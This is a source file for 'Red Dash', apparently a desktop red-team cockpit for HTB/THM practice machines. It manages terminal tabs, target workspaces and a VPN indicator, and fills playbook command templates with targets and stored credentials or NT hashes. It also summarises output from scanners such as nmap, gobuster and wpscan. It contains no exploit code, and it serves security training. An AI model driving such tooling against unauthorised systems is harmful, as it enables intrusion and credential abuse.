// Runs sandboxed (contextIsolation on, no Node). Everything that touches the
// system goes through the global `api` that preload.js exposes (it's a
// non-configurable window property, so it can't be re-declared with const here).
const $ = (id) => document.getElementById(id)

// small localStorage wrapper — UI conveniences only (panel widths, collapsed
// groups), so failures are silently ignored
const prefs = {
  get(k, d) { try { const v = localStorage.getItem('rd.' + k); return v == null ? d : JSON.parse(v) } catch { return d } },
  set(k, v) { try { localStorage.setItem('rd.' + k, JSON.stringify(v)) } catch {} }
}

// ---------- TERMINALS (tabbed) ----------
const TERM_OPTS = {
  cursorBlink: true,
  cursorStyle: 'bar',
  scrollback: 10000,
  fontSize: 14,
  lineHeight: 1.2,
  fontFamily: '"JetBrainsMono Nerd Font", "JetBrains Mono", ui-monospace, monospace',
  theme: {
    background: '#0e0e13',
    foreground: '#e4e4ec',
    cursor: '#ff4d6a',
    cursorAccent: '#0e0e13',
    selectionBackground: 'rgba(255, 59, 92, 0.28)',
    black: '#15151d',
    red: '#ff3b5c',
    green: '#3ddc97',
    yellow: '#ffb547',
    blue: '#7aa2ff',
    magenta: '#b392f0',
    cyan: '#5ad1e6',
    white: '#e4e4ec',
    brightBlack: '#55556a',
    brightRed: '#ff6b84',
    brightGreen: '#6ff0b6',
    brightYellow: '#ffcb7d',
    brightBlue: '#a3bfff',
    brightMagenta: '#ccb3f7',
    brightCyan: '#8be3f2',
    brightWhite: '#ffffff'
  }
}
// one entry per open terminal tab; `term` always points at the active one so
// the rest of the app can keep calling term.focus() / term.write() unchanged
const terms = new Map()   // id -> { term, fit, el, n }
let activeTermId = null
let nextTermId = 1
let term = null
const MAX_TERMS = 8

function printBannerTo(t) {
  const R = '\x1b[0m', RED = '\x1b[1;38;2;255;59;92m', DIM = '\x1b[38;2;85;85;106m', TXT = '\x1b[38;2;139;139;158m'
  t.writeln('')
  t.writeln(`  ${RED}\u25b6 RED DASH${R}  ${DIM}\u2502${R}  ${TXT}visual red team cockpit${R}`)
  t.writeln(`  ${DIM}${'\u2500'.repeat(38)}${R}`)
  t.writeln('')
}
// Ctrl+C copies when there's a selection (never interrupts by accident);
// Ctrl+Shift+K stays the playbook filter shortcut, not sent to the shell
function makeKeyHandler(t) {
  return (e) => {
    if (e.ctrlKey && e.shiftKey && e.key.toLowerCase() === 'k') return false
    // Ctrl+V / Ctrl+Shift+V = paste. Don't let the key itself reach the shell:
    // a stray ^V is zsh's "insert next key literally", which mangled the paste
    // (garbage at the start, text offset, Enter not running it). The browser's
    // own paste event still fires and xterm pastes it properly.
    if (e.ctrlKey && !e.altKey && e.key.toLowerCase() === 'v') return false
    if (e.type !== 'keydown' || !e.ctrlKey || e.key.toLowerCase() !== 'c') return true
    if (!t.hasSelection()) return true
    api.invoke('copy-text', t.getSelection()).then(ok => toast(ok ? 'Copied' : 'Copy failed'))
    return false
  }
}
function sendInsert(text) { if (activeTermId != null) api.send('term-insert', { id: activeTermId, text }) }

function createTerminal(activate = true) {
  if (terms.size >= MAX_TERMS) { toast(`Up to ${MAX_TERMS} terminals`); return activeTermId }
  const id = nextTermId++
  const el = document.createElement('div')
  el.className = 'term-instance'
  $('terminal').appendChild(el)
  const t = new Terminal(TERM_OPTS)
  const f = new FitAddon.FitAddon()
  t.loadAddon(f)
  t.open(el)
  t.onData(d => api.send('term-in', { id, data: d }))
  t.attachCustomKeyEventHandler(makeKeyHandler(t))
  // right-click copies the selection too (same as Ctrl+C / Ctrl+Shift+C)
  // right-click: copy the selection if there is one, otherwise paste
  el.addEventListener('contextmenu', async (e) => {
    e.preventDefault()
    if (t.hasSelection()) {
      const ok = await api.invoke('copy-text', t.getSelection())
      toast(ok ? 'Copied' : 'Copy failed')
    } else {
      const text = await api.invoke('paste-text')
      if (text) { t.paste(text); t.focus() }
    }
  })
  terms.set(id, { term: t, fit: f, el, n: nextTermId - 1 })
  printBannerTo(t)
  if (activate) activateTerm(id)
  // spawn the PTY once the element has a real on-screen size
  requestAnimationFrame(() => {
    try { f.fit() } catch {}
    api.send('term-open', { id, size: { cols: t.cols || 100, rows: t.rows || 30 } })
    if (id === activeTermId) api.send('term-resize', { id, size: { cols: t.cols || 100, rows: t.rows || 30 } })
    renderTermTabs()
  })
  renderTermTabs()
  return id
}

function activateTerm(id) {
  if (!terms.has(id)) return
  activeTermId = id
  term = terms.get(id).term
  for (const [tid, o] of terms) o.el.classList.toggle('active', tid === id)
  api.send('term-active', { id })
  renderTermTabs()
  fitActive()
  term.focus()
}

// the pty for this tab has gone (closed, or the user typed `exit`) — tear the
// tab down; never leave zero terminals
function disposeTerm(id) {
  const o = terms.get(id)
  if (!o) return
  try { o.term.dispose() } catch {}
  try { o.el.remove() } catch {}
  terms.delete(id)
  if (!terms.size) { createTerminal(true); return }
  if (activeTermId === id) activateTerm([...terms.keys()][terms.size - 1])
  else renderTermTabs()
}
function closeTerm(id) {
  if (!terms.has(id)) return
  api.send('term-close', { id })
  disposeTerm(id)
}

function renderTermTabs() {
  const bar = $('term-tabs')
  if (!bar) return
  bar.innerHTML = ''
  let i = 0
  for (const [id] of terms) {
    i++
    const tab = document.createElement('span')
    tab.className = 'term-tab' + (id === activeTermId ? ' active' : '')
    tab.title = 'Terminal ' + i
    const label = document.createElement('span')
    label.textContent = `${shellName} ${i}`
    tab.appendChild(label)
    if (terms.size > 1) {
      const x = document.createElement('span')
      x.className = 'term-tab-x'
      x.textContent = '\u00d7'
      x.title = 'Close this terminal'
      x.onclick = (e) => { e.stopPropagation(); closeTerm(id) }
      tab.appendChild(x)
    }
    tab.onclick = () => activateTerm(id)
    bar.appendChild(tab)
  }
  bar.querySelector('.active')?.scrollIntoView({ inline: 'nearest', block: 'nearest' })
}

function fitActive() {
  const o = terms.get(activeTermId)
  if (!o) return
  try {
    const proposed = o.fit.proposeDimensions()
    if (!proposed) return
    if (proposed.cols === o.term.cols && proposed.rows === o.term.rows) return
    o.fit.fit()
    api.send('term-resize', { id: activeTermId, size: { cols: o.term.cols, rows: o.term.rows } })
  } catch {}
}

api.on('term-out', ({ id, data }) => { const o = terms.get(id); if (o) o.term.write(data) })
api.on('term-exit', ({ id }) => disposeTerm(id))

const termAddBtn = $('term-add')
if (termAddBtn) termAddBtn.onclick = () => { createTerminal(true) }

// NB: the first terminal is created in INIT (below), once shellName/toast and
// the rest of the app's state exist — creating it here would hit them in their
// temporal dead zone and throw before the app finishes loading.

window.addEventListener('resize', fitActive)
setTimeout(fitActive, 300)
// re-measure once the font has loaded — measuring with the fallback font gave
// the shell the wrong width, so long or pasted lines wrapped in the wrong place
if (document.fonts) document.fonts.ready.then(fitActive)
// panel size changes (resizers, popups) don't fire window.resize
new ResizeObserver(fitActive).observe($('terminal'))

// ---------- STATE ----------
let target = { target: '', domain: '', workspace: '' }
let currentOutDir = ''
let shellName = 'shell'
let missingTools = new Set()
const DEFAULTS = {
  WORDLIST: '/usr/share/seclists/Discovery/Web-Content/common.txt',
  SUBLIST: '/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt'
}
// per-box data (ports + creds + checklist), saved to workspaces/<box>/box.json
const EMPTY_BOX = () => ({ ports: '', portsManual: false, creds: [], activeCred: -1, checklist: [] })
let box = EMPTY_BOX()
function activeCred() { return box.creds[box.activeCred] || null }

// single-quote a value for the shell only when it needs it, so plain
// usernames stay readable in the terminal
function shq(s) {
  return /^[A-Za-z0-9_@%+=:,.\/-]+$/.test(s) ? s : `'${s.replace(/'/g, `'\\''`)}'`
}
// `<hash>` is the NT hash; accept a pasted LM:NT pair and keep the NT half
function ntHash(h) { return h.includes(':') ? h.split(':').pop() : h }

function esc(s) {
  return String(s).replace(/[&<>"]/g, c => (
    { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]))
}

let toastTimer
function toast(msg) {
  const t = $('toast')
  t.textContent = msg
  t.classList.remove('hidden')
  clearTimeout(toastTimer)
  toastTimer = setTimeout(() => t.classList.add('hidden'), 1600)
}

// ---------- RESIZABLE PANELS ----------
const root = document.documentElement
function applyWidths() {
  root.style.setProperty('--left-w', prefs.get('leftW', 310) + 'px')
  root.style.setProperty('--right-w', prefs.get('rightW', 410) + 'px')
}
applyWidths()
for (const handle of document.querySelectorAll('.resizer')) {
  handle.addEventListener('mousedown', (e) => {
    e.preventDefault()
    const side = handle.dataset.side
    const startX = e.clientX
    const startW = prefs.get(side === 'left' ? 'leftW' : 'rightW', side === 'left' ? 310 : 410)
    handle.classList.add('dragging')
    document.body.classList.add('resizing')
    const move = (ev) => {
      const dx = ev.clientX - startX
      const w = Math.max(220, Math.min(640, side === 'left' ? startW + dx : startW - dx))
      prefs.set(side === 'left' ? 'leftW' : 'rightW', w)
      applyWidths()
    }
    const up = () => {
      handle.classList.remove('dragging')
      document.body.classList.remove('resizing')
      window.removeEventListener('mousemove', move)
      window.removeEventListener('mouseup', up)
    }
    window.addEventListener('mousemove', move)
    window.addEventListener('mouseup', up)
  })
  handle.addEventListener('dblclick', () => {
    prefs.set(handle.dataset.side === 'left' ? 'leftW' : 'rightW', handle.dataset.side === 'left' ? 310 : 410)
    applyWidths()
  })
}

// ---------- TARGET BAR ----------
const inTarget = $('in-target')
const inDomain = $('in-domain')
async function loadTarget() {
  target = await api.invoke('get-target')
  inTarget.value = target.target || ''
  inDomain.value = target.domain || ''
  updateTargetDisplay()
}
function updateTargetDisplay() {
  const t = target.target || target.domain
  const c = activeCred()
  const who = c && c.user ? ` · as ${c.user}` : ''
  $('term-target').textContent = t ? '▸ ' + [target.target, target.domain].filter(Boolean).join(' · ') + who : who.slice(3)
  document.title = t ? `Red Dash ▸ ${t}` : 'Red Dash'
}
// the box name shows in the top bar + target line; the terminal header now
// carries the tabs, so this just refreshes their labels (shell name)
function updateTermTitle() { renderTermTabs() }
async function setTarget() {
  target = await api.invoke('set-target', {
    target: inTarget.value.trim(), domain: inDomain.value.trim()
  })
  updateTargetDisplay(); renderExamples()
  const seg = document.querySelector('.target-seg')
  seg.classList.add('flash')
  setTimeout(() => seg.classList.remove('flash'), 500)
  toast(target.target || target.domain ? 'Target set — commands updated' : 'Target cleared')
}
$('btn-set-target').onclick = setTarget
for (const inp of [inTarget, inDomain]) {
  inp.addEventListener('keydown', (e) => { if (e.key === 'Enter') setTarget() })
}

// ---------- WORKSPACES ----------
const selWs = $('sel-workspace')
async function loadWorkspaces() {
  const list = await api.invoke('list-workspaces')
  selWs.innerHTML = '<option value="">— no box (scratch) —</option>'
  for (const w of list) {
    const o = document.createElement('option')
    o.value = w; o.textContent = w
    if (w === target.workspace) o.selected = true
    selWs.appendChild(o)
  }
}
function updateDeleteBtn() {
  $('btn-delete-workspace').disabled = !target.workspace
}
async function switchWorkspace(name) {
  await flushNote()
  focusTools = null; currentFocusKey = null; hideFocusBar()
  selectedNodeId = null
  const res = await api.invoke('set-workspace', name)
  currentOutDir = res.outputDir
  await loadTarget()   // each box has its own target
  updateDeleteBtn(); updateTermTitle()
  clearOutputView()
  await loadBox()
  refreshOutput(); renderExamples()
  if (activeTab === 'notes' || activeTab === 'loot') loadNote(activeTab)
  if (mapOpen) renderMap()
}
selWs.onchange = () => switchWorkspace(selWs.value)   // '' = back to scratch

const newboxModal = $('modal-newbox')
const newboxName = $('newbox-name')
async function createWorkspace() {
  const name = newboxName.value.trim()
  newboxModal.classList.add('hidden')
  if (!name) return
  // an IP typed but not SET yet still counts for the box being made from scratch
  if (!target.workspace && (inTarget.value.trim() !== (target.target || '') || inDomain.value.trim() !== (target.domain || ''))) await setTarget()
  const safe = await api.invoke('new-workspace', name)
  if (!safe) return toast('Invalid box name')
  await loadWorkspaces()
  selWs.value = safe
  await switchWorkspace(safe)
  toast(target.target || target.domain ? `Box "${safe}" ready` : `Box "${safe}" ready — now set its target`)
}
$('btn-new-workspace').onclick = () => {
  newboxName.value = ''
  newboxModal.classList.remove('hidden')
  newboxName.focus()
}
$('newbox-create').onclick = createWorkspace
$('newbox-cancel').onclick = () => newboxModal.classList.add('hidden')
newboxName.addEventListener('keydown', (e) => { if (e.key === 'Enter') createWorkspace() })

// ---------- DELETE BOX ----------
const deleteModal = $('modal-delete')
$('btn-delete-workspace').onclick = () => {
  if (!target.workspace) return
  $('delete-warning').textContent =
    `This permanently deletes workspaces/${target.workspace} — all its output, notes, and loot. This cannot be undone.`
  deleteModal.classList.remove('hidden')
  $('delete-cancel').focus()
}
$('delete-cancel').onclick = () => deleteModal.classList.add('hidden')
$('delete-confirm').onclick = async () => {
  const name = target.workspace
  deleteModal.classList.add('hidden')
  clearTimeout(noteTimer); noteDirty = false   // don't write notes into a box being deleted
  await api.invoke('delete-workspace', name)
  await loadTarget()
  currentOutDir = ''
  selWs.value = ''
  updateDeleteBtn(); updateTermTitle()
  await loadWorkspaces()
  clearOutputView()
  await loadBox()
  refreshOutput(); renderExamples()
  if (activeTab === 'notes' || activeTab === 'loot') loadNote(activeTab)
  toast(`Deleted ${name}`)
}

// ---------- RELOAD ----------
$('btn-reload').onclick = async () => { await flushNote(); location.reload() }

// ---------- VPN STATUS (HTB/THM openvpn or wireguard) ----------
let vpnIp = null   // last seen VPN IP, used as the default LHOST in the toolbox
async function checkVpn() {
  const v = await api.invoke('check-vpn')
  const el = $('vpn-status')
  vpnIp = v.connected ? v.ip : null
  if (v.connected) {
    el.className = 'pill ok'
    $('vpn-text').textContent = v.ip
    el.title = `${v.iface} — click to copy IP`
    el.onclick = async () => { await api.invoke('copy-text', v.ip); toast(`Copied ${v.ip}`) }
  } else {
    el.className = 'pill bad'
    $('vpn-text').textContent = 'offline'
    el.title = 'No tun/tap/wg interface found — connect your HTB/THM VPN'
    el.onclick = null
  }
}
setInterval(checkVpn, 3000)

// ---------- ENV CHECK (tools + seclists) ----------
let envPollTimer = null
let activeHint = null

async function checkEnv() {
  const env = await api.invoke('check-env')
  const dismissed = new Set(env.dismissed || [])
  let missingCount = 0
  missingTools = new Set(Object.entries(env.tools).filter(([, ok]) => !ok).map(([n]) => n))

  // only show what's still missing and not dismissed
  const chips = $('chips')
  chips.innerHTML = ''
  for (const [name, ok] of Object.entries(env.tools)) {
    if (ok || dismissed.has(name)) continue
    missingCount++
    const c = document.createElement('span')
    c.className = 'chip bad' + (activeHint === name ? ' active' : '')
    c.title = 'Click for the install command'
    c.textContent = name
    c.onclick = (e) => {
      e.stopPropagation()
      activeHint = name
      chips.querySelectorAll('.chip').forEach(x => x.classList.toggle('active', x === c))
      showHint(env.hints[name] || ('install ' + name))
    }
    const x = document.createElement('span')
    x.className = 'chip-dismiss'
    x.textContent = '×'
    x.title = "Don't ask about " + name + ' again'
    x.onclick = async (e) => {
      e.stopPropagation()
      await api.invoke('dismiss-tool', name)
      if (activeHint === name) hideHint()
      checkEnv()
    }
    c.appendChild(x)
    chips.appendChild(c)
  }
  if (!missingCount) chips.innerHTML = '<div class="empty">✓ Everything the playbook needs is installed.</div>'

  if (env.wordlist) DEFAULTS.WORDLIST = env.wordlist
  if (env.sublist) DEFAULTS.SUBLIST = env.sublist

  const btnUndismiss = $('btn-undismiss')
  const dismissedCount = (env.dismissed || []).length
  btnUndismiss.classList.toggle('hidden', dismissedCount === 0)
  btnUndismiss.textContent = `Show dismissed (${dismissedCount})`

  const allGood = missingCount === 0
  const toggle = $('btn-setup-toggle')
  toggle.classList.toggle('missing', !allGood)
  toggle.classList.toggle('all-good', allGood)
  $('setup-toggle-label').textContent = allGood ? 'setup ok' : `setup · ${missingCount} missing`

  const sl = $('sb-seclists')
  sl.textContent = env.seclists ? '✓ seclists' : '✗ seclists'
  sl.className = 'sb-item ' + (env.seclists ? 'ok-text' : 'bad-text')
  sl.title = env.seclists || 'SecLists not found — open setup for the install command'

  if (allGood) stopEnvPolling()
  renderExamples()
}
// keep re-checking in the background so chips clear the moment an install finishes
function startEnvPolling() {
  if (envPollTimer) return
  envPollTimer = setInterval(checkEnv, 4000)
}
function stopEnvPolling() {
  if (!envPollTimer) return
  clearInterval(envPollTimer)
  envPollTimer = null
}
function showHint(cmd) {
  $('hint-text').textContent = cmd
  $('hint-bar').classList.remove('hidden')
  const copyBtn = $('hint-copy')
  copyBtn.onclick = async (e) => {
    e.stopPropagation()
    const ok = await api.invoke('copy-text', cmd)
    copyBtn.textContent = ok ? 'Copied' : 'Copy failed'
    setTimeout(() => { copyBtn.textContent = 'Copy' }, 1200)
  }
}
function hideHint() {
  activeHint = null
  $('hint-bar').classList.add('hidden')
  $('chips').querySelectorAll('.chip').forEach(x => x.classList.remove('active'))
}
$('hint-close').onclick = hideHint
$('btn-recheck').onclick = () => { checkEnv(); startEnvPolling() }
$('btn-undismiss').onclick = async () => {
  await api.invoke('undismiss-tools')
  checkEnv(); startEnvPolling()
}

const setupDropdown = $('setup-dropdown')
$('btn-setup-toggle').onclick = (e) => {
  e.stopPropagation()
  setupDropdown.classList.toggle('hidden')
}
document.addEventListener('click', (e) => {
  if (setupDropdown.classList.contains('hidden')) return
  if (e.target.closest('#setup-wrap')) return
  setupDropdown.classList.add('hidden')
})

// ---------- PLAYBOOK (examples) ----------
let allExamples = []
const collapsed = new Set(prefs.get('collapsed', []))
const filterInput = $('ex-filter')

async function loadExamples() {
  allExamples = await api.invoke('get-examples')
  renderExamples()
}
// `forDisplay` swaps cred values for markers that prettyCmd turns into
// highlighted (and, for secrets, masked) chips — so a password never shows
// on screen in the playbook, only in the command that's sent to the shell
const MARK = { user: '\u0001U\u0001', pass: '\u0001P\u0001', hash: '\u0001H\u0001', ports: '\u0001O\u0001' }
function fillVars(cmd, forDisplay = false) {
  let s = cmd
    .replaceAll('{TARGET}', target.target || '{TARGET}')
    .replaceAll('{DOMAIN}', target.domain || '{DOMAIN}')
    .replaceAll('{OUT}', currentOutDir || 'output')
    .replaceAll('{WORDLIST}', DEFAULTS.WORDLIST)
    .replaceAll('{SUBLIST}', DEFAULTS.SUBLIST)
    .replaceAll('{PORTS}', box.ports ? (forDisplay ? MARK.ports : box.ports) : '{PORTS}')
  const c = activeCred()
  if (c) {
    const vals = { user: c.user, pass: c.pass, hash: c.hash && ntHash(c.hash) }
    for (const k of ['user', 'pass', 'hash']) {
      if (vals[k]) s = s.replaceAll(`<${k}>`, forDisplay ? MARK[k] : shq(vals[k]))
    }
  }
  return s
}
// escape, then shorten long absolute paths and highlight what still needs typing
function prettyCmd(cmd) {
  let s = esc(cmd).replaceAll(MARK.ports, `<span class="filled" title="${box.portsManual ? 'typed by you' : 'from nmap'}">${esc(box.ports)}</span>`)
  const c = activeCred()
  if (c) {
    s = s.replaceAll(MARK.user, `<span class="filled cred-fill">${esc(c.user)}</span>`)
      .replaceAll(MARK.pass, '<span class="filled cred-fill" title="password hidden">••••••</span>')
      .replaceAll(MARK.hash, `<span class="filled cred-fill" title="NT hash">${esc(ntHash(c.hash).slice(0, 6))}…</span>`)
  }
  if (currentOutDir) s = s.replaceAll(esc(currentOutDir), '<span class="filled">$OUT</span>')
  for (const k of ['WORDLIST', 'SUBLIST']) {
    const v = esc(DEFAULTS[k])
    s = s.replaceAll(v, `<span class="filled" title="${v}">…/${esc(DEFAULTS[k].split('/').pop())}</span>`)
  }
  return s.replace(/\{[A-Z]+\}|&lt;[a-z_]+&gt;/g, m => `<span class="var">${m}</span>`)
}
function renderExamples() {
  const box = $('examples')
  const q = filterInput.value.trim().toLowerCase()
  box.innerHTML = ''
  const groups = {}
  let shown = 0
  for (const ex of allExamples) {
    if (focusTools && !focusTools.has(ex.tool)) continue
    if (q && ![ex.tool, ex.name, ex.command, ex.note].join(' ').toLowerCase().includes(q)) continue
    ;(groups[ex.tool] = groups[ex.tool] || []).push(ex)
    shown++
  }
  $('ex-count').textContent = q ? `${shown}/${allExamples.length}` : allExamples.length
  if (!shown) {
    box.innerHTML = `<div class="empty">${q ? 'No commands match “' + esc(q) + '”.' : 'No examples loaded.'}</div>`
    return
  }
  for (const tool of Object.keys(groups)) {
    const g = document.createElement('div')
    // while filtering, show every match regardless of collapsed state
    g.className = 'tool-group' + (!q && collapsed.has(tool) ? ' collapsed' : '')
    const title = document.createElement('div')
    title.className = 'tool-title'
    title.innerHTML = `<span class="caret"></span>${esc(tool)}` +
      (missingTools.has(tool) ? '<span class="missing-tag" title="Not installed — see setup">MISSING</span>' : '') +
      `<span class="count">${groups[tool].length}</span>`
    title.onclick = () => {
      if (collapsed.has(tool)) collapsed.delete(tool); else collapsed.add(tool)
      prefs.set('collapsed', [...collapsed])
      g.classList.toggle('collapsed')
    }
    g.appendChild(title)
    const items = document.createElement('div')
    items.className = 'tool-items'
    for (const ex of groups[tool]) {
      const el = document.createElement('div')
      el.className = 'ex'
      el.title = 'Click to drop into the terminal'
      el.innerHTML = `
        <div class="ex-name">${ex.mine ? '<span class="star">★</span> ' : ''}${esc(ex.name)}</div>
        <div class="ex-cmd">${prettyCmd(fillVars(ex.command, true))}</div>
        ${ex.note ? `<div class="ex-note">${esc(ex.note)}</div>` : ''}`
      el.onclick = () => {
        // fill at click time so it always uses the current ports / cred
        insertToTerm(fillVars(ex.command))
        term.focus()
        el.classList.add('sent')
        setTimeout(() => el.classList.remove('sent'), 900)
      }
      if (ex.mine) {
        const del = document.createElement('span')
        del.className = 'ex-del'
        del.textContent = '×'
        del.title = 'Delete this command'
        del.onclick = async (e) => {
          e.stopPropagation()
          if (!confirm(`Delete "${ex.name}"?`)) return
          await api.invoke('delete-example', ex.mineIndex)
          loadExamples()
        }
        el.appendChild(del)
      }
      items.appendChild(el)
    }
    g.appendChild(items)
    box.appendChild(g)
  }
}
filterInput.addEventListener('input', renderExamples)
filterInput.addEventListener('keydown', (e) => {
  if (e.key === 'Escape') { filterInput.value = ''; renderExamples(); term.focus() }
})
$('btn-collapse-all').onclick = () => {
  const tools = [...new Set(allExamples.map(x => x.tool))]
  const allCollapsed = tools.every(t => collapsed.has(t))
  collapsed.clear()
  if (!allCollapsed) tools.forEach(t => collapsed.add(t))
  prefs.set('collapsed', [...collapsed])
  renderExamples()
}

// ---------- ADD EXAMPLE ----------
const modal = $('modal')
$('btn-add-example').onclick = () => { modal.classList.remove('hidden'); $('ex-tool').focus() }
$('ex-cancel').onclick = () => modal.classList.add('hidden')
async function saveExample() {
  const ex = {
    tool: $('ex-tool').value.trim() || 'other',
    name: $('ex-name').value.trim() || 'My command',
    command: $('ex-cmd').value.trim(),
    note: $('ex-note').value.trim()
  }
  if (!ex.command) { $('ex-cmd').focus(); return }
  await api.invoke('add-example', ex)
  modal.classList.add('hidden')
  for (const id of ['ex-cmd', 'ex-name', 'ex-note']) $(id).value = ''
  await loadExamples()
  toast('Command saved')
}
$('ex-save').onclick = saveExample
for (const id of ['ex-tool', 'ex-name', 'ex-cmd', 'ex-note']) {
  $(id).addEventListener('keydown', (e) => { if (e.key === 'Enter') saveExample() })
}

// ---------- OUTPUT ----------
let selectedFile = null
let showRaw = false
const outputView = $('output-view')

function relTime(ms) {
  const s = Math.round((Date.now() - ms) / 1000)
  if (s < 60) return 'just now'
  if (s < 3600) return Math.floor(s / 60) + 'm ago'
  if (s < 86400) return Math.floor(s / 3600) + 'h ago'
  return new Date(ms).toLocaleDateString()
}
function fmtSize(n) {
  if (n < 1024) return n + ' B'
  if (n < 1048576) return (n / 1024).toFixed(1) + ' KB'
  return (n / 1048576).toFixed(1) + ' MB'
}
async function refreshOutput() {
  const list = await api.invoke('list-output')
  const box = $('output-list')
  box.innerHTML = ''
  $('sb-files').textContent = target.workspace
    ? `${list.length} output file${list.length === 1 ? '' : 's'}`
    : 'no box selected'
  if (!target.workspace) {
    box.innerHTML = '<div class="empty">Pick or create a box (top right) to start collecting output.</div>'
    return
  }
  if (!list.length) {
    box.innerHTML = '<div class="empty">No output yet.<br>Run a scan from the playbook — it lands here automatically.</div>'
    return
  }
  for (const f of list) {
    const parts = f.name.split('/')
    const tag = parts.length > 1 ? parts[0] : 'file'
    const rest = parts.length > 1 ? parts.slice(1).join('/') : f.name
    const el = document.createElement('div')
    el.className = 'out-file' + (f.name === selectedFile ? ' active' : '') +
      (Date.now() - f.mtime < 120000 ? ' fresh' : '')
    el.title = `${f.name} · ${fmtSize(f.size)}`
    el.innerHTML = `<span class="tag">${esc(tag)}</span><span class="n">${esc(rest)}</span><span class="t">${esc(relTime(f.mtime))}</span>`
    el.onclick = () => {
      selectedFile = f.name
      showRaw = false
      box.querySelectorAll('.out-file').forEach(x => x.classList.toggle('active', x === el))
      openOutput()
    }
    box.appendChild(el)
  }
  // a scan still writing to the open file — re-render it live
  if (selectedFile && list.some(f => f.name === selectedFile)) openOutput(true)
}
async function openOutput(keepScroll) {
  if (!selectedFile) return
  const scroll = outputView.scrollTop
  const txt = await api.invoke('read-output', selectedFile)
  const summary = buildSummary(selectedFile, txt)
  $('output-view-head').classList.remove('hidden')
  $('output-view-name').textContent = selectedFile
  const rawBtn = $('btn-raw-toggle')
  rawBtn.classList.toggle('hidden', !summary)
  rawBtn.textContent = showRaw ? 'SUMMARY' : 'RAW'
  rawBtn.onclick = () => { showRaw = !showRaw; openOutput() }
  if (!summary || showRaw) {
    outputView.classList.add('raw')
    outputView.textContent = txt || '(empty file)'
  } else {
    outputView.classList.remove('raw')
    outputView.innerHTML = summary
  }
  if (keepScroll) outputView.scrollTop = scroll
}
function clearOutputView() {
  selectedFile = null
  $('output-view-head').classList.add('hidden')
  outputView.classList.remove('raw')
  outputView.innerHTML = target.workspace ? '<div class="empty">Pick a file above to read it.</div>' : ''
}

// fs.watch fires several times per write — coalesce into one refresh
let outputRefreshTimer
api.on('output-changed', () => {
  clearTimeout(outputRefreshTimer)
  outputRefreshTimer = setTimeout(() => { refreshOutput(); autoPorts(); if (mapOpen) renderMap() }, 250)
})
$('btn-refresh-output').onclick = refreshOutput
// keep the "2m ago" labels honest
setInterval(() => { if (activeTab === 'output' && target.workspace) refreshOutput() }, 60000)

// ---- parsers: per-tool "just the findings" summaries ----
// Return an HTML string, or null to fall back to the raw file.
function buildSummary(relPath, txt) {
  const tool = relPath.split('/')[0]
  if (relPath.endsWith('.xml') && txt.includes('<nmaprun')) return renderNmapTable(txt)
  if (tool === 'ffuf' && relPath.toLowerCase().endsWith('.json')) return renderFfuf(txt)
  if (tool === 'gobuster') return renderGobuster(txt)
  if (tool === 'feroxbuster') return renderFerox(txt)
  if (tool === 'nikto') return renderPrefixFindings(txt, l => l.startsWith('+ '))
  if (tool === 'wpscan') return renderPrefixFindings(txt, l => l.startsWith('[+]') || l.startsWith('[!]'))
  if (tool === 'whatweb') return renderWhatweb(txt)
  return null
}
function renderNmapTable(xmlText) {
  let doc
  try { doc = new DOMParser().parseFromString(xmlText, 'text/xml') }
  catch { return null }
  const hosts = [...doc.querySelectorAll('host')]
  if (!hosts.length) return '<div class="empty">No hosts yet — the scan may still be running.</div>'
  let html = ''
  for (const h of hosts) {
    const addr = h.querySelector('address')?.getAttribute('addr') || '?'
    const ports = [...h.querySelectorAll('port')]
      .filter(p => p.querySelector('state')?.getAttribute('state') === 'open')
    html += `<div class="nmap-host">${esc(addr)} <span class="dim">· ${ports.length} open</span></div>`
    if (!ports.length) { html += '<div class="dim">No open ports found.</div>'; continue }
    html += '<table class="out-table"><thead><tr><th>Port</th><th>Service</th><th>Version</th></tr></thead><tbody>'
    for (const p of ports) {
      const svc = p.querySelector('service')
      const ver = ['product', 'version', 'extrainfo'].map(a => svc?.getAttribute(a)).filter(Boolean).join(' ')
      html += `<tr><td class="port">${esc(p.getAttribute('portid'))}/${esc(p.getAttribute('protocol'))}</td>` +
        `<td class="svc">${esc(svc?.getAttribute('name') || '')}</td><td class="ver">${esc(ver)}</td></tr>`
    }
    html += '</tbody></table>'
  }
  return html
}
// rows are arrays of cells; `statusCol` (index) gets colored by HTTP class
function buildTable(headers, rows, statusCol = -1) {
  if (!rows.length) return '<div class="empty">Nothing found yet — the scan may still be running, or everything was filtered.</div>'
  let html = `<div class="dim">${rows.length} result${rows.length === 1 ? '' : 's'}</div>`
  html += '<table class="out-table"><thead><tr>' + headers.map(h => `<th>${esc(h)}</th>`).join('') + '</tr></thead><tbody>'
  for (const r of rows) {
    html += '<tr>' + r.map((c, i) => i === statusCol
      ? `<td class="st st-${esc(String(c)[0])}">${esc(c)}</td>`
      : `<td>${esc(c)}</td>`).join('') + '</tr>'
  }
  return html + '</tbody></table>'
}
function renderFfuf(txt) {
  let data
  try { data = JSON.parse(txt) } catch { return null }
  const rows = (data.results || []).map(r => {
    let display = r.url || r.input?.FUZZ || ''
    // vhost fuzzing keeps `url` constant; the discovered name is in `host`
    if (r.host) {
      try {
        if (new URL(r.url).hostname !== r.host) display = r.host
      } catch { if (r.host !== r.url) display = r.host }
    }
    return [r.status, r.length, display]
  })
  return buildTable(['Status', 'Size', 'URL / Host'], rows, 0)
}
function renderGobuster(txt) {
  const re = /^(.+?)\s+\(Status:\s*(\d+)\)\s*\[Size:\s*(\d+)\]/
  const rows = []
  for (const line of txt.split('\n')) {
    const m = line.match(re)
    if (m) rows.push([m[2], m[3], m[1].replace(/^Found:\s*/, '').trim()])
  }
  if (!rows.length) return null
  return buildTable(['Status', 'Size', 'Found'], rows, 0)
}
function renderFerox(txt) {
  const re = /^(\d{3})\s+\S+\s+\d+l\s+\d+w\s+(\d+)c\s+(\S+)/
  const rows = []
  for (const line of txt.split('\n')) {
    const m = line.match(re)
    if (m) rows.push([m[1], m[2], m[3]])
  }
  if (!rows.length) return null
  return buildTable(['Status', 'Size', 'URL'], rows, 0)
}
function renderPrefixFindings(txt, matchFn) {
  const lines = txt.split('\n').map(l => l.trim()).filter(matchFn)
  if (!lines.length) return null
  return '<ul class="finding-list">' +
    lines.map(l => `<li${l.startsWith('[!]') ? ' class="warn"' : ''}>${esc(l)}</li>`).join('') + '</ul>'
}
function renderWhatweb(txt) {
